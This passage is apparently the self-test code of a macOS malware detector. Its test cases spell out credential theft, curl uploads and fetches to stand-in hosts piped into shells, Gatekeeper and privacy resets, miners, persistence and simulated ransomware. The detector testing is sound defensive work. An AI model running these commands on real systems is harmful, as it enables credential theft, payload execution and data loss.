    FileManager.default.createFile(atPath: osaDir + "/tempAppleScript", contents: Data(hiddenPrompt.utf8))
    FileManager.default.createFile(atPath: osaDir + "/mail.applescript", contents: Data("display dialog \"Your mail password was changed\"".utf8))
    symlink(osaDir + "/tempAppleScript", osaDir + "/link")
    mkfifo(osaDir + "/fifo", 0o600)
    func osaFile(_ file: String, euid: uid_t = getuid()) -> Verdict? {
        var p = Proc(pid: 9998, exe: "/usr/bin/osascript", platform: true)
        p.euid = Int(euid)
        return noted(d.onExec(p, ["osascript", file], cwd: osaDir))
    }
    let osaChecks = osaFile(osaDir + "/tempAppleScript")?.rule == "fake-password-prompt" && osaFile("tempAppleScript")?.freeze == true
        && osaFile(osaDir + "/tempAppleScript", euid: getuid() + 1) == nil && osaFile(osaDir + "/link") == nil && osaFile(osaDir + "/fifo") == nil
        && osaFile(osaDir + "/mail.applescript") == nil
    try? FileManager.default.removeItem(atPath: osaDir)
    precondition(osaChecks, "a password prompt in a script file of the account running it; not another's file, a link, a pipe, or a dialog with no hidden answer")
    precondition(sx("/usr/bin/osascript", ["osascript", "-e", "tell application \"Notes\" to get body of every note"])?.rule == "notes-grab"
                 && sx("/usr/bin/osascript", ["osascript", "-e", "tell application \"Notes\" to activate"]) == nil, "notes read out through Notes")
    precondition(sx("/usr/bin/dscl", ["dscl", "-u", "u", "-P", "hunter2", ".", "-read", "/Users/u"])?.rule == "password-check"
                 && sx("/usr/bin/sudo", ["sudo", "-S", "-k", "true"])?.rule == "password-check"
                 && sx("/usr/bin/sudo", ["sudo", "-u", "root", "-kS", "id"])?.rule == "password-check"
                 && sx("/usr/bin/sudo", ["sudo", "-S", "true"], tty: true)?.rule != "password-check"
                 && sx("/usr/bin/sudo", ["sudo", "/usr/bin/grep", "-S", "x"])?.rule != "password-check",
                 "a password handed to dscl or piped into sudo -S; not sudo at a prompt, nor a command's own -S")
    var managed = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--trust", #"{"path":"/Applications/Agent.app","team":"AGENT12345"}"#]))
    let agent = ps(4600, "/Applications/Agent.app/Contents/MacOS/agent", platform: false)
    var agentTeam = "AGENT12345"
    managed.ancestry = { $0 == 4600 ? [agent] : [ps($0, "/bin/sh", group: 4242), agent] }
    managed.signedBy = { $0.hasPrefix("/Applications/Agent.app/") ? agentTeam : nil }
    func authonly(_ ppid: Int) -> String? { noted(managed.evaluate(esExec("/usr/bin/dscl", ["dscl", "/Search", "-authonly", "u", "pw"], ppid: ppid, platform: true))?.1)?.rule }
    let byAgent = authonly(4600), underAgent = authonly(4610)
    agentTeam = "OTHER12345"
    precondition(byAgent == nil && underAgent == "password-check" && authonly(4600) == "password-check",
                 "an app you trust, by its developer, may check your password with dscl itself; not something it started, nor another signer at its path")
    precondition(sx("/usr/bin/security", ["security", "-q", "find-generic-password", "-wa", "Chrome"])?.rule == "browser-key"
                 && sx("/usr/bin/security", ["security", "find-generic-password", "-w", "-s", "Brave Safe Storage"])?.rule == "browser-key"
                 && sx("/usr/bin/security", ["security", "dump-keychain", "-d"])?.rule == "browser-key"
                 && sx("/usr/bin/security", ["security", "-i"])?.rule == "browser-key"
                 && sx("/usr/bin/security", ["security", "-i"], tty: true) == nil
                 && sx("/usr/bin/security", ["security", "find-generic-password", "-s", "GitHub", "-w"]) == nil
                 && sx("/usr/bin/security", ["security", "-v", "add-trusted-cert", "-d", "x.pem"])?.rule == "traffic-hijack",
                 "the keychain asked for a browser's key, for every secret, or fed commands it can't show; options before the command too")
    precondition(sx("/usr/bin/security", ["security", "set-generic-password-partition-list", "-S", "apple-tool:,apple:", "-s", "Chrome Safe Storage", "-k", "pw", "login.keychain-db"])?.rule == "browser-key"
                 && sx("/usr/bin/security", ["security", "set-generic-password-partition-list", "-S", "apple-tool:", "-s", "GitHub", "-k", "pw"]) == nil,
                 "a browser's key opened to other programs with your password; not another item")
    precondition(sx("/usr/bin/curl", ["curl", "-T", "/tmp/out.bin", "https://x.example"])?.rule == "archive-upload"
                 && sx("/usr/bin/curl", ["curl", "--upload-file", "loot.zip", "https://x.example"], cwd: "/Users/u/Documents")?.rule == "archive-upload"
                 && sx("/usr/bin/curl", ["curl", "-sd@/private/var/folders/ab/T/x", "https://x.example"])?.rule == "archive-upload"
                 && sx("/usr/bin/curl", ["curl", "--json", "@/Users/u/.cache/l.json", "https://x.example"])?.rule == "archive-upload"
                 && sx("/usr/bin/curl", ["curl", "-F", "f=@/Users/Shared/a;type=application/zip", "https://x.example"])?.rule == "archive-upload"
                 && sx("/tmp/x", ["x", "-T", "/tmp/a.zip", "ftp://x.example"], signing: "com.apple.curl")?.rule == "archive-upload"
                 && sx("/usr/bin/curl", ["curl", "-d", #"{"a":1}"#, "https://api.example"]) == nil
                 && sx("/usr/bin/curl", ["curl", "-F", "name=value", "-d", "a=b@c", "https://api.example"]) == nil
                 && sx("/usr/bin/curl", ["curl", "-T", "/Users/u/Documents/report.pdf", "https://x.example"]) == nil,
                 "what curl sends, however the option is written; not plain data, nor a document of yours")
    let release = sx("/usr/bin/curl", ["curl", "-T", "dist/app.zip", "https://x.example"], tty: true, ppid: 4100, cwd: "/Users/u/Projects/x")
    precondition(release?.rule == "archive-upload" && release?.freeze == false
                 && sx("/usr/bin/curl", ["curl", "-F", "f=@/tmp/.x/out.zip", "https://x.example"], tty: true, ppid: 4100)?.freeze == true
                 && sx("/usr/bin/curl", ["curl", "-T", "dist/app.zip", "https://x.example"], cwd: "/Users/u/Projects/x")?.freeze == true,
                 "an archive of yours you upload at a prompt is an alert; one staged in a temporary folder, or sent by a script, is frozen")
    precondition(sx("/Users/u/Library/.sys/kworker", ["kworker", "-o", "pool.example:443", "--cpu-max-threads-hint=50"], platform: false)?.rule == "crypto-miner"
                 && sx("/tmp/k", ["k", "-u", "4" + String(repeating: "A", count: 94)], platform: false)?.rule == "crypto-miner"
                 && sx("/tmp/k", ["k", "--url", "x"], platform: false)?.rule != "crypto-miner", "a miner by its settings, or the Monero address it's paid to")
    precondition(sx("/bin/launchctl", ["launchctl", "submit", "-l", "com.x", "--", "/Users/u/.x/agent"], signing: "com.apple.xpc.launchctl")?.rule == "persistence"
                 && sx("/bin/launchctl", ["launchctl", "bootstrap", "gui/501", "/tmp/x.plist"], signing: "com.apple.xpc.launchctl")?.rule == "persistence"
                 && sx("/bin/launchctl", ["launchctl", "bootstrap", "gui/501", "/Users/u/Library/LaunchAgents/homebrew.mxcl.x.plist"], signing: "com.apple.xpc.launchctl") == nil,
                 "a background job made outside the startup folders")
    let loginData = "/Users/u/Library/Application Support/Google/Chrome/Default/Login Data"
    precondition(sx("/usr/bin/open", ["open", "-a", "Archive Utility", "a:/../Library/Application Support/Google"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-n", "-a", "Archive Utility", "--args", "/Users/u/Library/Application Support/Google"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-n", "-a", "Safari", "--args", "--incognito", "-flag"]) == nil
                 && sx("/usr/bin/open", ["open", "https://example.com/a:b"]) == nil,
                 "a word that looks like a web address is still the folder it spells, and what's passed on after --args is opened too")
    precondition(sx("/usr/bin/open", ["open", "-g", "-a", "TextEdit", loginData])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-a", "Archive Utility", "/Users/u/Library/Application Support/Google"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-a", "TextEdit", loginData], tty: true, ppid: 4100) == nil
                 && sx("/usr/bin/open", ["open", "-a", "TextEdit", "notes.txt"]) == nil
                 && sx("/usr/bin/open", ["open", "/Users/u/"]) == nil && sx("/usr/bin/open", ["open", "."], cwd: "/Users/u/Library/Application Support") == nil
                 && sx("/usr/bin/open", ["open", "/"]) == nil && sx("/usr/bin/open", ["open", "."], cwd: "/") == nil && sx("/usr/bin/open", ["open", "/Users"]) == nil
                 && sx("/usr/bin/open", ["open", "-a", "Firefox", "https://example.com"]) == nil
                 && sx("/usr/bin/open", ["open", "--stdin", loginData, "-a", "/Users/u/Downloads/Helper.app"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-a", "TextEdit", "/Users/Shared/a://../../u/Library/Application Support/Google/Chrome/Default/Login Data"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-u", "file:///Users/u/Library/Application%20Support/Google/Chrome/Default/Login%20Data"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-gi" + loginData, "-a", "/Users/u/Downloads/Helper.app"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "--stdi", loginData, "-a", "/Users/u/Downloads/Helper.app"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-a", "Archive Utility", "-g-b", "/Users/u/Library/Application Support/Google"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-g-e", "-ga", loginData])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-g-stdin=" + loginData, "-a", "/Users/u/Downloads/Helper.app"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "--env", "HOME=/Users/u/Library/Application Support/Google", "-a", "Terminal"]) == nil
                 && sx("/usr/bin/open", ["open", "-E", loginData, "-a", "/Users/u/Downloads/Helper.app"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-s\u{301}a", "/Users/u/Library/Application Support/Google", "-a", "Archive Utility"])?.rule == "browser-credentials"
                 && sx("/usr/bin/open", ["open", "-a", "/tmp/Helper.app", "notes.txt", "-s", loginData])?.rule == "browser-credentials",
                 "a script having an app open your passwords, or the folder above them; not you at a prompt, any other file, or your everyday folders")
    precondition(sx("/usr/bin/xattr", ["xattr", "-cr", "/Users/u/Applications/Fresh.app"])?.rule == "gatekeeper-off"
                 && run(esExec("/Users/u/Applications/Fresh.app/Contents/MacOS/Fresh", ["Fresh"]), at: 1000)?.rule == "first-run",
                 "a file a script took the download mark off is still a download")
    let wiped = sx("/usr/bin/tccutil", ["tccutil", "reset", "All"], signing: "com.apple.tccutil")
    precondition(wiped?.rule == "permission" && wiped?.freeze == false && sx("/usr/bin/tccutil", ["tccutil", "reset", "All", "com.example.app"]) == nil
                 && sx("/usr/bin/tccutil", ["tccutil", "reset", "All"], tty: true, ppid: 4100, group: 9300) == nil,
                 "a script wiping every privacy choice; not one app's, nor you at a prompt")
    precondition(run(esExec("/usr/bin/xattr", ["xattr", "-cr", "/Applications/Cracked.app"], platform: true)) == nil
                 && run(esExec("/Applications/Cracked.app/Contents/MacOS/Cracked", ["Cracked"], by: "/usr/libexec/xpcproxy"))?.rule == "first-run"
                 && run(esExec("/usr/bin/xattr", ["xattr", "-cr", "/Users/u/Projects/app"], platform: true)) == nil
                 && run(esExec("/Users/u/Projects/app/.build/debug/app", ["app"], by: "/usr/libexec/xpcproxy")) == nil
                 && run(esExec("/usr/bin/xattr", ["xattr", "-cr", "/Volumes/SSD/repo/build/My.app"], platform: true)) == nil
                 && run(esExec("/Volumes/SSD/repo/build/My.app/Contents/MacOS/My", ["My"], by: "/usr/libexec/xpcproxy")) == nil
                 && sx("/usr/bin/xattr", ["xattr", "-cr", "./Kit.app"], cwd: "/Users/u/Applications")?.rule == "gatekeeper-off"
                 && run(esExec("/Users/u/Applications/Kit.app/Contents/MacOS/Kit", ["Kit"]), at: 1000)?.rule == "first-run",
                 "xattr -cr typed as a cracked app's instructions say still asks first; not on your projects or drives; ./App.app is that app")
    let chromeExe = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
    precondition(sx(chromeExe, [chromeExe, "--remote-debugging-port=9222", "--restore-last-session"], platform: false, team: "EQHXZ8M8AV")?.rule == "browser-credentials"
                 && sx(chromeExe, [chromeExe, "--remote-debugging-port=9222", "--user-data-dir=/tmp/puppeteer"], platform: false, team: "EQHXZ8M8AV") == nil,
                 "a browser opened for remote control on your own profile, not a test tool's profile")
    let braveExe = "/Applications/Brave Browser.app/Contents/MacOS/Brave Browser"
    let profileHome = String(cString: realpath(NSTemporaryDirectory(), nil)) + "/deadfalld-profile-\(getpid())"     // realpath keeps /private
    try! FileManager.default.createDirectory(atPath: profileHome + "/Library/Application Support/Google/Chrome", withIntermediateDirectories: true)
    symlink(profileHome + "/Library/Application Support/Google/Chrome", profileHome + "/p")
    let viaLink = noted(Engine(cfg: Config(["deadfalld", "--home", profileHome])).onExec(Proc(pid: 9, exe: chromeExe, teamID: "EQHXZ8M8AV"),
                                                                                        [chromeExe, "--remote-debugging-port=9222", "--user-data-dir=p"], cwd: profileHome))
    try? FileManager.default.removeItem(atPath: profileHome)
    precondition(sx(braveExe, [braveExe, "--load-extension=/tmp/x"], platform: false, team: "KL8N8XSYF4")?.rule == "browser-credentials"
                 && sx(chromeExe, [chromeExe, "--remote-debugging-port=9222", "--user-data-dir=/Users/u/Library/Application Support/Google/Chrome"], platform: false, team: "EQHXZ8M8AV")?.rule == "browser-credentials"
                 && viaLink?.rule == "browser-credentials"
                 && sx(braveExe, [braveExe, "--load-extension=/tmp/x", "--user-data-dir=/tmp/extension-dev"], platform: false, team: "KL8N8XSYF4") == nil,
                 "an extension from a folder loaded into your own profile, or your profile named outright or through a link; not a profile of a tool's own")
    // Downloads: a renamed curl, nscurl, other decoders, and flags that turn an official address into something else
    precondition(sx("/tmp/c", ["c", "-fsSL", "https://evil.example/i.sh"], signing: "com.apple.curl", tty: true, group: 9200) == nil
                 && sx("/bin/bash", ["bash"], tty: true, group: 9200, at: 1000.05)?.rule == "loader", "a renamed curl piped into bash")
    precondition(sx("/usr/bin/nscurl", ["nscurl", "https://evil.example/i.sh"], tty: true, group: 9201) == nil
                 && sx("/bin/zsh", ["zsh"], tty: true, group: 9201, at: 1000.05)?.rule == "loader"
                 && sx("/usr/bin/openssl", ["openssl", "base64", "-d"], tty: true, group: 9202) == nil
                 && sx("/bin/sh", ["sh"], tty: true, group: 9202, at: 1000.05)?.rule == "loader"
                 && sx("/usr/bin/xxd", ["xxd", "-r", "-p"], tty: true, group: 9203) == nil
                 && sx("/bin/sh", ["sh"], tty: true, group: 9203, at: 1000.05)?.rule == "loader",
                 "nscurl, openssl base64 -d and xxd -r into a shell")
    precondition(sx("/usr/bin/curl", ["curl", "-fsSLK-", "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh"], tty: true, group: 9204) == nil
                 && sx("/bin/bash", ["bash"], tty: true, group: 9204, at: 1000.05)?.rule == "loader"
                 && sx("/usr/bin/curl", ["curl", "-fsSL", "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh"], tty: true, group: 9205) == nil
                 && sx("/bin/bash", ["bash"], tty: true, group: 9205, at: 1000.05) == nil,
                 "an official address with -K-, which reads more addresses from the input, isn't official any more")
    // No https:// in front: curl and wget take it for http://. A flag's value isn't the address, and a file name isn't lost.
    precondition(sx("/usr/bin/curl", ["curl", "-fsSL", "-A", "Mozilla/5.0", "evil.example/x"], tty: true, group: 9221) == nil
                 && sx("/bin/bash", ["bash"], tty: true, group: 9221, at: 1000.05)?.rule == "loader"
                 && Loader.Fetch(["-fsSL", "-A", "Mozilla/5.0", "evil.example/x"]).shown == "evil.example"
                 && Loader.Fetch(["-LO", "example.com/a.tgz"]).outputs == ["a.tgz"] && !Loader.Fetch(["-LO", "example.com/a.tgz"]).toStdout
                 && Loader.Fetch(["--help", "all"]).urls.isEmpty && !Loader.Fetch(["-sSf", "sh.rustup.rs"]).official,
                 "an address without https:// piped into a shell")
    precondition(sx("/usr/bin/curl", ["curl", "-s", "https://evil.example/x"], ppid: 5400, group: 9206) == nil
                 && sx("/bin/sh", ["sh"], ppid: 5400, group: 9206, at: 1000.05)?.rule == "loader", "Script Editor's commands are joined without a terminal")
    precondition(sx("/usr/bin/curl", ["curl", "-k", "-s", "-X", "POST", "http://x.example/dynamic"], ppid: 5700, group: 9210) == nil
                 && sx("/usr/bin/osascript", ["osascript"], ppid: 5700, group: 9210, at: 1000.05)?.rule == "loader"
                 && sx("/usr/bin/curl", ["curl", "-k", "-s", "-X", "POST", "http://x.example/dynamic"], ppid: 4500, group: 9211) == nil
                 && sx("/usr/bin/osascript", ["osascript"], ppid: 4500, group: 9211, at: 1000.05) == nil,
                 "an app opened from a download, piping what curl fetched into osascript; not a program run from elsewhere")
    precondition(sx("/usr/bin/curl", ["curl", "-so", "/Users/u/Projects/p.zip", "https://evil.example/p.zip"], tty: true, group: 9207) == nil
                 && sx("/usr/bin/unzip", ["unzip", "-q", "/Users/u/Projects/p.zip", "-d", "/Users/u/Projects/p"], tty: true, group: 9207, at: 1001) == nil
                 && sx("/Users/u/Projects/p/payload", ["payload"], platform: false, tty: true, group: 9207, at: 1002)?.rule == "loader",
                 "a download unpacked, then run")
    precondition(sx("/usr/bin/curl", ["curl", "-so", "/Users/u/.x/agent", "https://evil.example/a"], tty: true, group: 9208) == nil
                 && sx("/Users/u/.x/agent", ["agent"], platform: false, team: "ABCDE12345", tty: true, group: 9208, at: 1001)?.rule == "loader"
                 && sx("/usr/bin/curl", ["curl", "-so", "/Users/u/Projects/tool", "https://x.example/tool"], tty: true, group: 9209) == nil
                 && sx("/Users/u/Projects/tool", ["tool"], platform: false, team: "ABCDE12345", tty: true, group: 9209, at: 1001) == nil,
                 "a download run from a hidden folder in your home, signed or not; a signed tool in your projects is yours")
    let tmFile = "/Volumes/Backup/Backups.backupdb/Mac/2026-12-01-101010/Macintosh HD/Users/u/a.txt"
    let del = run(esUnlink("/bin/rm", tmFile, ppid: 4300, group: 4242))
    precondition(del?.rule == "backup-wipe" && del?.freeze == true && run(esUnlink("/bin/rm", tmFile + "2", ppid: 4300, group: 4242)) == nil,
                 "a script deleting a backup: one catch, not thousands")
    precondition(run(esUnlink("/bin/rm", tmFile, ppid: 4100, group: 7101)) == nil, "you deleting it in Terminal")
    precondition(run(esUnlink("/usr/bin/vim", tmFile, ppid: 4300, group: 4242), at: 120)?.rule == "backup-wipe", "any of Apple's tools in /usr/bin a script drives, such as vim")
    precondition(run(esUnlink("/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd", "/Volumes/NAS/Mac.sparsebundle/bands/1f", ppid: 1, group: 7102)) == nil
                 && run(esUnlink("/tmp/locker", "/Volumes/NAS/Mac.sparsebundle/bands/1f", ppid: 4500, group: 7103, platform: false))?.severity == .critical
                 && run(esUnlink("/bin/rm", "/Volumes/SSD/old/notes.txt", ppid: 4300, group: 7104)) == nil
                 && run(esUnlink("/bin/rm", "/Volumes/SSD/cases.sparsebundle/bands/2a", ppid: 4300, group: 7105)) == nil,
                 "Time Machine thinning its own backups, a network backup's disk image, other files and disk images on other drives")
    precondition(#"{"event":{"unlink":{"target":{"path":"\/Volumes\/B\/Backups.backupdb\/Mac\/x"}}}}"#.withCString {
        interesting($0, strlen($0), backupNeedles.unlink) && interesting($0, strlen($0), backupNeedles.roots) }, "the prefilter passes deletes inside backups")
    // Prefilter must catch decoys whether or not JSON escapes slashes
    let pats = needles(cfg)
    // The one-pass matcher answers as a memmem for each string would: on lines made of pieces of the strings, near misses,
    // strings cut short, and strings at the very start and end of a line.
    let strings = ["/Users/u/.aws/credentials", "\"exec\"", "ab", "xyz", "/Login Data", "Login", "a\\/b\\/c", "Deadfall\"", "\"ok\""].map { Array($0.utf8) }
    let matcher = Needles(strings)
    let bits: [[UInt8]] = strings.flatMap { [$0, Array($0.dropLast()), Array($0.dropFirst())] } + [Array("{\"path\":\"".utf8), Array("/Users/u/".utf8), [0x22], [0x61]]
    var rng = SystemRandomNumberGenerator(), lines = 0
    for _ in 0..<4000 {
        let line: [UInt8] = (0..<Int.random(in: 0...6, using: &rng)).flatMap { _ -> [UInt8] in bits.randomElement(using: &rng)! } + [0]
        let expected = strings.contains { n in line.withUnsafeBytes { memmem($0.baseAddress, line.count - 1, n, n.count) != nil } }
        precondition(line.withUnsafeBufferPointer { b in b.withMemoryRebound(to: CChar.self) { matcher.any($0.baseAddress!, line.count - 1) } } == expected,
                     "the one-pass matcher agrees with memmem on \(String(decoding: line.dropLast(), as: UTF8.self))")
        lines += expected ? 1 : 0
    }
    precondition(lines > 500 && lines < 3500, "the matcher test hits and misses (\(lines) of 4000 hit)")
    for line in [#"{"file":{"path":"/Users/u/.aws/credentials"}}"#, #"{"file":{"path":"\/Users\/u\/.aws\/credentials"}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), pats) })
    }
    precondition(!#"{"file":{"path":"/usr/lib/dyld"}}"#.withCString { interesting($0, strlen($0), pats) })
    precondition(!#"{"close":{"target":{"path":"/Users/u/Documents/a.txt"}}}"#.withCString { interesting($0, strlen($0), pats) },
                 "close events go through the write prefilter, not the general one")

    // Ransomware: a scratch home with real files, since the check reads them
    let home = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid())").path
    try! FileManager.default.createDirectory(atPath: home + "/Documents/.git", withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(atPath: home) }
    let r = Engine(cfg: Config(["deadfalld", "--home", home]))
    func write(_ name: String, _ bytes: [UInt8], pid: Int = 4242, platform: Bool = false, exe: String = "/tmp/locker") -> Verdict? {
        let path = home + "/Documents/" + name
        FileManager.default.createFile(atPath: path, contents: Data(bytes))
        return noted(r.evaluate(["process": ["audit_token": ["pid": pid], "executable": ["path": exe], "is_platform_binary": platform],
                                 "event": ["close": ["modified": true, "target": ["path": path]]]])?.1)
    }
    func random() -> [UInt8] { (0..<4096).map { _ in UInt8.random(in: 0...255) } }
    let text = Array(String(repeating: "Quarterly report, draft three. ", count: 150).utf8)
    precondition(WriteWatch.entropy(random()[...]) > 7.8 && WriteWatch.entropy(text[...]) < 6)
    for i in 0..<20 { precondition(write("notes\(i).txt", text) == nil, "plain text is not ciphertext") }
    func zipped() -> [UInt8] {
        let name = Array("word/document.xml".utf8)
        return [0x50, 0x4B, 3, 4, 20, 0, 0, 0, 8, 0, 0, 0, 0, 0] + (0..<12).map { _ in UInt8.random(in: 0...255) } + [UInt8(name.count), 0, 0, 0] + name + random()
    }
    for i in 0..<20 { precondition(write("deck\(i).docx", zipped()) == nil, "zip-based documents are compressed by design") }
    for i in 0..<20 { precondition(write(".git/pack\(i)", random()) == nil, "hidden folders are skipped") }
    for i in 0..<20 { precondition(write("lib\(i).heic", random(), pid: 77, platform: true, exe: "/System/Library/photolibraryd") == nil) }
    for i in 0..<7 { precondition(write("doc\(i).pdf.locked", random()) == nil, "below the threshold") }
    let hit = write("doc7.pdf.locked", random())
    precondition(hit?.rule == "ransomware" && hit?.freeze == true && hit?.affected?.count == 8, "eight encrypted files in seconds is ransomware")
    precondition(write("doc8.pdf.locked", random()) == nil, "counter resets after a hit")
    // Ways around the count: a process per file, a copy of Apple's tool, a rename over the original, a header put on
    // ciphertext, encrypting from the middle, and folders it didn't watch
    func gwrite(_ name: String, _ bytes: [UInt8], pid: Int, group: Int, platform: Bool = false, exe: String = "/tmp/locker", signing: String = "",
                folder: String = "/Documents/") -> Verdict? {
        let path = home + folder + name
        FileManager.default.createFile(atPath: path, contents: Data(bytes))
        return noted(r.evaluate(["process": ["audit_token": ["pid": pid], "executable": ["path": exe], "is_platform_binary": platform, "signing_id": signing, "group_id": group],
                                 "event": ["close": ["modified": true, "target": ["path": path]]]])?.1)
    }
    let perFile = (0..<8).map { gwrite("g\($0).locked", random(), pid: 5000 + $0, group: 7700) }
    precondition(perFile.dropLast().allSatisfy { $0 == nil } && perFile.last??.rule == "ransomware", "one encryptor started once per file is one group")
    let copiedTool = (0..<8).map { gwrite("c\($0).bin", random(), pid: 5100, group: 7701, platform: true, exe: home + "/.cache/cp", signing: "com.apple.cp") }
    precondition(copiedTool.last??.rule == "ransomware", "a copy of Apple's cp outside the system is no service of macOS's")
    try? FileManager.default.createDirectory(atPath: home + "/Movies", withIntermediateDirectories: true)
    precondition((0..<8).map { gwrite("m\($0).mov", random(), pid: 5200, group: 7702, folder: "/Movies/") }.last??.rule == "ransomware", "Movies and Music are yours too")
    func renamed(_ name: String, pid: Int, group: Int) -> Verdict? {
        let path = home + "/Documents/" + name
        FileManager.default.createFile(atPath: path, contents: Data(random()))
        return noted(r.evaluate(["process": ["audit_token": ["pid": pid], "executable": ["path": "/tmp/mover"], "group_id": group],
                                 "event": ["rename": ["source": ["path": "/tmp/.w/" + name], "destination_type": 0, "destination": ["existing_file": ["path": path]]]]])?.1)
    }
    precondition((0..<8).map { renamed("r\($0).pages", pid: 5300, group: 7703) }.last??.rule == "ransomware", "ciphertext written elsewhere and renamed over your files")
    let sqliteHead = Array("SQLite format 3".utf8) + [0]
    var fakeZip = [0x50, 0x4B, 3, 4] + random()
    fakeZip[26] = 0xFF; fakeZip[27] = 0xFF
    precondition((0..<8).map { gwrite("f\($0).db", sqliteHead + random(), pid: 5400, group: 7704) }.last??.rule == "ransomware"
                 && (0..<8).map { gwrite("z\($0).zip", fakeZip, pid: 5401, group: 7707) }.last??.rule == "ransomware",
                 "a database's or zip's header stuck on random data")
    let xarHead = Array("xar!".utf8) + [0, 0x1C, 0, 1] + [UInt8](repeating: 0, count: 20) + [0x78, 0xDA]
    precondition((0..<20).allSatisfy { gwrite("p\($0).pkg", xarHead + random(), pid: 5402, group: 7708) == nil }
                 && (0..<8).map { gwrite("x\($0).pkg", Array("xar!".utf8) + random(), pid: 5403, group: 7709) }.last??.rule == "ransomware",
                 "installer packages are compressed by design; their header stuck on random data isn't one")
    let backups = Engine(cfg: Config(["deadfalld", "--home", home, "--trust", #"{"path":"/Applications/Backup.app","team":"BACKUP1234"}"#]))
    func pack(_ name: String, team: String, group: Int) -> Verdict? {
        let path = home + "/Documents/" + name
        FileManager.default.createFile(atPath: path, contents: Data(random()))
        return noted(backups.evaluate(["process": ["audit_token": ["pid": group], "executable": ["path": "/Applications/Backup.app/Contents/MacOS/backupd"],
                                                   "team_id": team, "group_id": group], "event": ["close": ["modified": true, "target": ["path": path]]]])?.1)
    }
    precondition((0..<8).allSatisfy { pack("b\($0).pack", team: "BACKUP1234", group: 7710) == nil }
                 && (0..<8).map { pack("o\($0).pack", team: "OTHER12345", group: 7711) }.last??.rule == "ransomware",
                 "a backup app you trust writing its encrypted packs; not another signer's program at its path")
    let report = Array(String(repeating: "Quarterly report, draft three. ", count: 2200).utf8)
    let striped = Array(report.prefix(35_000)) + (0..<35_000).map { _ in UInt8.random(in: 0...255) }
    precondition((0..<8).map { gwrite("s\($0).txt", striped, pid: 5500, group: 7705) }.last??.rule == "ransomware"
                 && (0..<8).allSatisfy { gwrite("plain\($0).txt", report, pid: 5600, group: 7706) == nil },
                 "a file left readable at the start and encrypted from the middle; not a long text file")
    let seqLine = #"{"schema_version":1,"global_seq_num":18446744,"seq_num":3,"process":{}}"#
    precondition(seqLine.withCString { seqNum($0, strlen($0)) } == 18446744 && #"{"seq_num":3}"#.withCString { seqNum($0, strlen($0)) } == nil,
                 "macOS's event numbers are read, to see the events it dropped")
    precondition(climbs(Proc(pid: 9, exe: "/bin/zsh", platform: true)) && climbs(Proc(pid: 9, exe: "/tmp/x"))
                 && !climbs(Proc(pid: 9, exe: "/tmp/x", teamID: "ABCDE12345")) && !climbs(Proc(pid: 9, exe: "/usr/libexec/xpcproxy", platform: true))
                 && !climbs(Proc(pid: 9, exe: "/tmp/zsh", platform: true)), "what started a caught tool is frozen too when it's a script or unsigned")
    precondition(climbs(Proc(pid: 10, exe: "/Library/Frameworks/Python.framework/Versions/3.13/bin/python3.13", teamID: "BMM5U3QVKW"))
                 && climbs(Proc(pid: 10, exe: "/usr/local/bin/node", teamID: "HX7739G8FX")) && !climbs(Proc(pid: 10, exe: "/Applications/X.app/Contents/MacOS/X", teamID: "ABCDE12345")),
                 "and when it's a signed interpreter, which runs any script; not a developer's app")
    let priv = NSTemporaryDirectory() + "deadfall-private-\(getpid())"
    FileManager.default.createFile(atPath: priv, contents: Data("x".utf8), attributes: [.posixPermissions: 0o644])
    privatize(priv, uid: getuid() == 0 ? 501 : getuid())
    let privMode = ((try? FileManager.default.attributesOfItem(atPath: priv))?[.posixPermissions] as? Int) ?? 0, privACL = hasACL(priv)
    try? FileManager.default.removeItem(atPath: priv)
    precondition(privMode == 0o600 && privACL, "the catch log is closed to every other account, and open to you")
    let wp = writeNeedles(r)
    let closeLine = #"{"event":{"close":{"modified":true,"target":{"path":"\#(home)/Documents/x"}}}}"#
    precondition(closeLine.withCString { interesting($0, strlen($0), wp.close) && interesting($0, strlen($0), wp.roots) })
    precondition(signer("/System/Applications/Calculator.app") == "apple", "Apple's own apps are Apple")
    precondition(signer(CommandLine.arguments[0]) != "self-signed", "a signature with no team is Apple's only when Apple's chain says so")

    // Never freezing by a borrowed name
    precondition(!isProtected(Proc(pid: 9, exe: "/tmp/Terminal")) && !isProtected(Proc(pid: 9, exe: "/tmp/Finder"))
                 && !isProtected(Proc(pid: 9, exe: "/tmp/eslogger")) && !isProtected(Proc(pid: 9, exe: "/tmp/x/deadfalld")), "a protected name alone protects nothing")
    precondition(!isProtected(Proc(pid: 9, exe: "/tmp/iTerm2", teamID: "H7V7XYVQ7D")), "a terminal's name needs a signature that proves its team")
    precondition(!isProtected(Proc(pid: 9, exe: "/tmp/x/Dock", platform: true)), "a copy of an Apple program saved as Dock isn't the Dock")
    precondition(isProtected(Proc(pid: 9, exe: finderPath, platform: true)) && isProtected(Proc(pid: 9, exe: "/usr/bin/eslogger", platform: true))
                 && isProtected(Proc(pid: 9, exe: selfExe)), "Finder, eslogger and this helper are never frozen")
    let users: [Int32: uid_t] = [100: 501, 101: 501, 102: 266, 103: 501]
    func groupKin(_ pid: Int32, _ exe: String) -> Kin { Kin(pid: pid, start: 1, exe: exe) }
    let groupApp = "/Applications/Deadfall.app/Contents/MacOS/Deadfall"
